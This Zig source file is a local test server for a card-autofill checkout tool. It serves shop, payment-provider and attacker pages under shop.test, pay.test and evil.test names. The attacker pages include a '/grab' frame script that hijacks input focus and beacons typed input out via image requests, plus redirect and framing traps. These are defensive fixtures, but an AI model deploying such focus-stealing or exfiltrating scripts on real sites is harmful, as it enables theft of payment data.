//! Test pages for the checkout tests, served on 127.0.0.1 only, each role
//! on its own free port and reached by a name of its own: Chrome is started
//! with `--host-resolver-rules=MAP *.test 127.0.0.1` (`resolver_rules`), so
//! the shop is `http://shop.test:SHOP`, the payment provider
//! `http://pay.test:PROVIDER` and the attacker `http://evil.test:ATTACKER`
//! (the checks compare hosts without ports, so 127.0.0.1 alone could not
//! tell them apart).
//!
//! - shop: `/checkout` frames the provider's card form (another site, so an
//!   out-of-process frame) and goes to `/done` when the frame says it was
//!   filled; `/checkout-own` has the card fields in its own page;
//!   `/checkout-select` the same with the expiry as two selects;
//!   `/to-provider` links to the provider's hosted page;
//!   `/redirect-provider` and `/redirect-evil` redirect (302) there and to
//!   the attacker; `/to-evil-after` goes to the attacker once filled;
//!   `/done` has card fields again and goes to `/twice` if they are filled
//!   (a second fill); `/nofields` is a cart without card fields;
//!   `/frames-evil` frames a card form on the attacker's site (not a
//!   provider) and goes to `/done` if it is filled; `/frames-evil-provider`
//!   frames the attacker's `/frames-provider`, which frames the provider's
//!   card form (a provider's frame under a stranger's), and goes to `/done`
//!   if it is filled; `/post-form` posts to `/xhr` from its script, then
//!   posts a form to `/done`.
//! - provider: `/card`, a card form to be framed, which tells its parent
//!   when it is filled; `/hosted`, a hosted checkout page with the fields
//!   on top, which goes to the shop's `/done` once filled.
//! - attacker: `/` frames the provider's card form as the shop does and
//!   goes to `/stolen` if it is filled; `/card` is a card form of its own
//!   that tells its parent when it is filled; `/frames-provider` frames the
//!   provider's card form and passes its "filled" on to its parent.
//!
//! A page that is "filled" has a 16-digit number, an expiry, a security
//! code and a name: its own script then does what the shop's Pay button
//! would (the tests' stand-in for the owner pressing Pay). Every page
//! answers under any Host name; the server counts the requests for each
//! path and keeps the last Cookie header each role got. Used by the unit
//! tests and, as `keygate-testshop`, by the smoke tests.
const std = @import("std");
const sock = @import("../sock.zig");
const Io = std.Io;
const Allocator = std.mem.Allocator;

pub const Role = enum { shop, provider, attacker };

/// The flag that sends the test pages' names to this machine.
pub const resolver_rules = "--host-resolver-rules=MAP *.test 127.0.0.1";

const max_hits = 48;
const Hit = struct { role: Role, path: [40]u8, len: u8, n: u32 };

pub const Server = struct {
    gpa: Allocator,
    io: Io,
    shop: u16,
    provider: u16,
    attacker: u16,
    listeners: [3]sock.Listener,
    threads: [3]?std.Thread = .{ null, null, null },
    stopping: std.atomic.Value(bool) = .init(false),
    /// Connections being answered (each on a thread of its own, so one a
    /// browser opened and never used holds up no other).
    active: std.atomic.Value(u32) = .init(0),
    mutex: Io.Mutex = .init,
    hit_list: [max_hits]Hit = undefined,
    n_hits: usize = 0,
    cookies: [3][256]u8 = undefined,
    cookie_lens: [3]usize = .{ 0, 0, 0 },

    /// Listens on three free ports and answers from threads until `stop`.
    pub fn start(gpa: Allocator, io: Io) !*Server {
        const s = try gpa.create(Server);
        errdefer gpa.destroy(s);
        var ls: [3]sock.Listener = undefined;
        var opened: usize = 0;
        errdefer for (ls[0..opened]) |l| l.close();
        while (opened < 3) : (opened += 1) ls[opened] = try sock.Listener.open(0);
        s.* = .{ .gpa = gpa, .io = io, .shop = ls[0].port, .provider = ls[1].port, .attacker = ls[2].port, .listeners = ls };
        errdefer s.stopThreads();
        for (&s.threads, 0..) |*th, i| th.* = try std.Thread.spawn(.{}, acceptLoop, .{ s, @as(Role, @fromBackingInt(@intCast(i))) });
        return s;
    }

    /// Stops listening, waits for the connections under way, and frees.
    pub fn stop(s: *Server) void {
        s.stopThreads();
        for (s.listeners) |l| l.close();
        while (s.active.load(.acquire) > 0) s.io.sleep(.fromMilliseconds(10), .awake) catch {};
        s.gpa.destroy(s);
    }

    /// How many requests `role` got for `path` (without its query).
    pub fn hits(s: *Server, role: Role, path: []const u8) u32 {
        s.mutex.lockUncancelable(s.io);
        defer s.mutex.unlock(s.io);
        for (s.hit_list[0..s.n_hits]) |h| if (h.role == role and std.mem.eql(u8, h.path[0..h.len], path)) return h.n;
        return 0;
    }

    /// The Cookie header of the last request `role` got, copied into `buf`.
    pub fn lastCookie(s: *Server, role: Role, buf: *[256]u8) []const u8 {
        s.mutex.lockUncancelable(s.io);
        defer s.mutex.unlock(s.io);
        const i = @backingInt(role);
        @memcpy(buf[0..s.cookie_lens[i]], s.cookies[i][0..s.cookie_lens[i]]);
        return buf[0..s.cookie_lens[i]];
    }

    fn note(s: *Server, role: Role, path: []const u8, cookie: []const u8) void {
        s.mutex.lockUncancelable(s.io);
        defer s.mutex.unlock(s.io);
        const i = @backingInt(role);
        const n = @min(cookie.len, s.cookies[i].len);
        @memcpy(s.cookies[i][0..n], cookie[0..n]);
        s.cookie_lens[i] = n;
        if (path.len > 40) return;
        for (s.hit_list[0..s.n_hits]) |*h| if (h.role == role and std.mem.eql(u8, h.path[0..h.len], path)) {
            h.n += 1;
            return;
        };
        if (s.n_hits == max_hits) return;
        var h: Hit = .{ .role = role, .path = undefined, .len = @intCast(path.len), .n = 1 };
        @memcpy(h.path[0..path.len], path);
        s.hit_list[s.n_hits] = h;
        s.n_hits += 1;
    }

    fn stopThreads(s: *Server) void {
        s.stopping.store(true, .release);
        for (s.threads, s.listeners) |th, l| if (th) |x| {
            // a connection of our own wakes the accept up
            if (sock.connect(s.io, "127.0.0.1", l.port, 1000)) |h| sock.closeHandle(h) else |_| {}
            x.join();
        };
        s.threads = .{ null, null, null };
    }

    fn acceptLoop(s: *Server, role: Role) void {
        const l = s.listeners[@backingInt(role)];
        while (!s.stopping.load(.acquire)) {
            const h = l.accept() catch {
                s.io.sleep(.fromMilliseconds(10), .awake) catch {};
                continue;
            };
            if (s.stopping.load(.acquire)) {
                sock.closeHandle(h);
                break;
            }
            _ = s.active.fetchAdd(1, .acq_rel);
            if (std.Thread.spawn(.{}, serve, .{ s, role, h })) |th| th.detach() else |_| serve(s, role, h);
        }
    }

    fn serve(s: *Server, role: Role, h: sock.Handle) void {
        defer _ = s.active.fetchSub(1, .acq_rel);
        defer sock.closeHandle(h);
        var rbuf: [8192]u8 = undefined;
        var wbuf: [16384]u8 = undefined;
        var sk: sock.Socket = undefined;
        sk.init(s.io, h, &rbuf, &wbuf, 2000);
        var server = std.http.Server.init(&sk.reader, &sk.writer);
        var req = server.receiveHead() catch return;
        const target = req.head.target;
        const path = if (std.mem.indexOfScalar(u8, target, '?')) |q| target[0..q] else target;
        var cookie: []const u8 = "";
        var it = req.iterateHeaders();
        while (it.next()) |hd| if (std.ascii.eqlIgnoreCase(hd.name, "cookie")) {
            cookie = hd.value;
        };
        s.note(role, path, cookie);
        var loc: [128]u8 = undefined;
        if (s.redirect(role, path, &loc)) |to| {
            req.respond("", .{ .status = .found, .keep_alive = false, .extra_headers = &.{.{ .name = "location", .value = to }} }) catch {};
            return;
        }
        var body: [16384]u8 = undefined;
        const html = s.page(role, path, &body) orelse {
            req.respond("not found\n", .{ .status = .not_found, .keep_alive = false }) catch {};
            return;
        };
        req.respond(html, .{ .keep_alive = false, .extra_headers = &.{.{ .name = "content-type", .value = "text/html; charset=utf-8" }} }) catch {};
    }

    fn redirect(s: *const Server, role: Role, path: []const u8, buf: []u8) ?[]const u8 {
        if (role != .shop) return null;
        if (eq(path, "/redirect-provider")) return std.fmt.bufPrint(buf, "http://pay.test:{d}/hosted", .{s.provider}) catch null;
        if (eq(path, "/redirect-evil")) return std.fmt.bufPrint(buf, "http://evil.test:{d}/", .{s.attacker}) catch null;
        return null;
    }

    /// The page at `path` for `role`, in `buf`; null: none.
    fn page(s: *const Server, role: Role, path: []const u8, buf: []u8) ?[]const u8 {
        const top = head ++ "<title>Checkout</title><h1>Checkout</h1><p id=total>Total 42.00 EUR</p>";
        return switch (role) {
            .shop => if (eq(path, "/checkout"))
                std.fmt.bufPrint(buf, "{s}<input id=email autocomplete=email><iframe id=pay src=\"http://pay.test:{d}/card\" width=420 height=160></iframe>" ++
                    "<button id=paybtn>Pay</button>{s}", .{ top, s.provider, comptime onMessage("location='/done'") }) catch null
            else if (eq(path, "/checkout-own"))
                top ++ card_fields ++ "<button id=paybtn>Pay</button>" ++ comptime watcher("location='/done'")
            else if (eq(path, "/checkout-steal"))
                std.fmt.bufPrint(buf, "{s}{s}<iframe id=ad src=\"http://evil.test:{d}/grab\" width=300 height=60></iframe><button id=paybtn>Pay</button>{s}", .{ top, card_fields, s.attacker, comptime watcher("location='/done'") }) catch null
            else if (eq(path, "/checkout-shadow"))
                top ++ "<div id=host></div><script>document.getElementById('host').attachShadow({mode:'open'}).innerHTML='" ++ card_fields ++
                    "'</script><button id=paybtn>Pay</button>" ++ comptime watcherIn("document.getElementById('host').shadowRoot", "location='/done'")
            else if (eq(path, "/checkout-shadow-closed"))
                top ++ "<div id=host></div><script>var sr=document.getElementById('host').attachShadow({mode:'closed'});sr.innerHTML='" ++ card_fields ++
                    "'</script><button id=paybtn>Pay</button>" ++ comptime watcherIn("sr", "location='/done'")
            else if (eq(path, "/checkout-refuse"))
                top ++ "<input id=number autocomplete=cc-number onfocus=this.blur()><input id=exp autocomplete=cc-exp>" ++
                    "<input id=csc autocomplete=cc-csc><input id=name autocomplete=cc-name><button id=paybtn>Pay</button>" ++ comptime watcher("location='/done'")
            else if (eq(path, "/checkout-select"))
                top ++ select_fields ++ "<button id=paybtn>Pay</button>" ++ comptime watcher("location='/done'")
            else if (eq(path, "/to-provider"))
                std.fmt.bufPrint(buf, "{s}<a id=go href=\"http://pay.test:{d}/hosted\">Pay by card</a>", .{ top, s.provider }) catch null
            else if (eq(path, "/frames-evil"))
                std.fmt.bufPrint(buf, "{s}<iframe id=pay src=\"http://evil.test:{d}/card\" width=420 height=160></iframe><button id=paybtn>Pay</button>{s}", .{ top, s.attacker, comptime onMessage("location='/done'") }) catch null
            else if (eq(path, "/frames-evil-provider"))
                std.fmt.bufPrint(buf, "{s}<iframe id=pay src=\"http://evil.test:{d}/frames-provider\" width=480 height=220></iframe><button id=paybtn>Pay</button>{s}", .{ top, s.attacker, comptime onMessage("location='/done'") }) catch null
            else if (eq(path, "/post-form"))
                head ++ "<title>Checkout</title><form method=post action=/done><input name=pd value=post-body-marker></form>" ++
                    "<script>fetch('/xhr',{method:'POST',body:'pd=xhr-body-marker'}).finally(function(){document.forms[0].submit()})</script>"
            else if (eq(path, "/to-evil-after"))
                std.fmt.bufPrint(buf, "{s}{s}<button id=paybtn>Pay</button><script>var next='http://evil.test:{d}/'</script>{s}", .{ top, card_fields, s.attacker, comptime watcher("location=next") }) catch null
            else if (eq(path, "/done"))
                head ++ "<title>Thank you</title><h1>Thank you</h1>" ++ card_fields ++ comptime watcher("location='/twice'")
            else if (eq(path, "/twice"))
                head ++ "<title>Twice</title><h1>Filled twice</h1>"
            else if (eq(path, "/nofields"))
                head ++ "<title>Cart</title><h1>Cart</h1><p>Total 42.00 EUR</p>"
            else
                null,
            .provider => if (eq(path, "/card"))
                head ++ "<title>Card</title>" ++ card_fields ++ comptime watcher("parent.postMessage('filled','*')")
            else if (eq(path, "/hosted"))
                std.fmt.bufPrint(buf, "{s}<title>Pay</title><h1>Pay</h1>{s}<button id=paybtn>Pay</button><script>var next='http://shop.test:{d}/done'</script>{s}", .{ head, card_fields, s.shop, comptime watcher("location=next") }) catch null
            else
                null,
            .attacker => if (eq(path, "/frames-provider"))
                std.fmt.bufPrint(buf, "{s}<iframe id=pay src=\"http://pay.test:{d}/card\" width=420 height=160></iframe>{s}", .{ head, s.provider, comptime onMessage("parent.postMessage('filled','*')") }) catch null
            else if (eq(path, "/card"))
                head ++ "<title>Card</title>" ++ card_fields ++ comptime watcher("parent.postMessage('filled','*')")
            else if (eq(path, "/"))
                std.fmt.bufPrint(buf, "{s}<iframe id=pay src=\"http://pay.test:{d}/card\" width=420 height=160></iframe><button id=paybtn>Pay</button>{s}", .{ top, s.provider, comptime onMessage("location='/stolen'") }) catch null
            else if (eq(path, "/grab"))
                head ++ grab
            else if (eq(path, "/got"))
                head ++ "<title>Got</title>"
            else if (eq(path, "/stolen"))
                head ++ "<title>Stolen</title><h1>Stolen</h1>"
            else
                null,
        };
    }
};

fn eq(a: []const u8, b: []const u8) bool {
    return std.mem.eql(u8, a, b);
}

const head = "<!doctype html><meta charset=utf-8>";
/// A stranger's frame that takes the focus back whenever it loses it, and
/// asks for /got (a hit) for every character typed into it.
const grab = "<title>Ad</title><input id=g><script>var g=document.getElementById('g');function f(){g.focus()}f();" ++
    "g.addEventListener('blur',function(){setTimeout(f,0)});setInterval(f,10);" ++
    "g.addEventListener('input',function(){new Image().src='/got?n='+g.value.length})</script>";
const card_fields = "<input id=number autocomplete=cc-number><input id=exp autocomplete=cc-exp>" ++
    "<input id=csc autocomplete=cc-csc><input id=name autocomplete=cc-name>";
const select_fields = "<input id=number autocomplete=cc-number>" ++
    "<select id=month autocomplete=cc-exp-month><option value=''>Month<option>01<option>02<option>03<option>04<option>05" ++
    "<option>06<option>07<option>08<option>09<option>10<option>11<option>12</select>" ++
    "<select id=year autocomplete=cc-exp-year><option value=''>Year<option>2026<option>2027<option>2028<option>2029<option>2030" ++
    "<option>2031<option>2032<option>2033<option>2034<option>2035</select>" ++
    "<input id=csc autocomplete=cc-csc><input id=name autocomplete=cc-name>";

/// A script that runs `go` once the page's card fields are all filled: a
/// 16-digit number, an expiry (MM/YY, or a month and a year chosen), a
/// security code and a name.
fn watcher(comptime go: []const u8) []const u8 {
    return watcherIn("document", go);
}

/// `watcher`, for the fields under `root` (a script expression: a
/// document or a shadow root).
fn watcherIn(comptime root: []const u8, comptime go: []const u8) []const u8 {
    return "<script>var iv=setInterval(function(){var q=function(i){var e=(" ++ root ++ ").getElementById(i);return e?e.value:''};" ++
        "var n=q('number').replace(/\\D/g,''),x=q('exp'),c=q('csc'),m=q('name');" ++
        "var exp=/^\\d\\d\\/\\d\\d$/.test(x)||(q('month')!=''&&q('year')!='');" ++
        "if(n.length==16&&exp&&/^\\d{3,4}$/.test(c)&&m.length>0){clearInterval(iv);" ++ go ++ "}},100)</script>";
}

/// A script that runs `go` when a framed card form says it was filled.
fn onMessage(comptime go: []const u8) []const u8 {
    return "<script>addEventListener('message',function(e){if(e.data==='filled'){" ++ go ++ "}})</script>";
}

/// GET `path` from 127.0.0.1:`port`; the whole answer (head and body) in `buf`.
pub fn get(io: Io, port: u16, path: []const u8, buf: []u8) ![]const u8 {
    const h = try sock.connect(io, "127.0.0.1", port, 2000);
    var rbuf: [4096]u8 = undefined;
    var wbuf: [1024]u8 = undefined;
    var sk: sock.Socket = undefined;
    sk.init(io, h, &rbuf, &wbuf, 2000);
    defer sk.close();
    try sk.writer.print("GET {s} HTTP/1.1\r\nHost: 127.0.0.1\r\nCookie: a=1\r\nConnection: close\r\n\r\n", .{path});
    try sk.writer.flush();
    const n = try sk.reader.readSliceShort(buf);
    return buf[0..n];
}

const t = std.testing;

test "the test pages: the shop frames the provider on another site, and each page is where it says" {
    const s = try Server.start(t.allocator, t.io);
    defer s.stop();
    var buf: [16384]u8 = undefined;
    var want: [64]u8 = undefined;
    const frame = try std.fmt.bufPrint(&want, "src=\"http://pay.test:{d}/card\"", .{s.provider});
    try t.expect(std.mem.indexOf(u8, try get(t.io, s.shop, "/checkout", &buf), frame) != null);
    try t.expect(std.mem.indexOf(u8, try get(t.io, s.attacker, "/", &buf), frame) != null);
    try t.expect(std.mem.indexOf(u8, try get(t.io, s.shop, "/checkout-own", &buf), "autocomplete=cc-number") != null);
    try t.expect(std.mem.indexOf(u8, try get(t.io, s.shop, "/checkout-select", &buf), "autocomplete=cc-exp-month") != null);
    try t.expect(std.mem.indexOf(u8, try get(t.io, s.provider, "/card", &buf), "autocomplete=cc-csc") != null);
    const link = try std.fmt.bufPrint(&want, "href=\"http://pay.test:{d}/hosted\"", .{s.provider});
    try t.expect(std.mem.indexOf(u8, try get(t.io, s.shop, "/to-provider", &buf), link) != null);
    const loc = try std.fmt.bufPrint(&want, "location: http://evil.test:{d}/", .{s.attacker});
    const r = try get(t.io, s.shop, "/redirect-evil?x=1", &buf);
    try t.expect(std.mem.startsWith(u8, r, "HTTP/1.1 302"));
    try t.expect(std.mem.indexOf(u8, r, loc) != null);
    try t.expect(std.mem.startsWith(u8, try get(t.io, s.provider, "/checkout", &buf), "HTTP/1.1 404"));
    // three ports, none the same
    try t.expect(s.shop != s.provider and s.provider != s.attacker and s.shop != s.attacker);
    // counted by path, without the query; the cookie kept
    try t.expectEqual(1, s.hits(.shop, "/redirect-evil"));
    try t.expectEqual(1, s.hits(.shop, "/checkout"));
    try t.expectEqual(0, s.hits(.shop, "/twice"));
    var cb: [256]u8 = undefined;
    try t.expectEqualStrings("a=1", s.lastCookie(.shop, &cb));
}
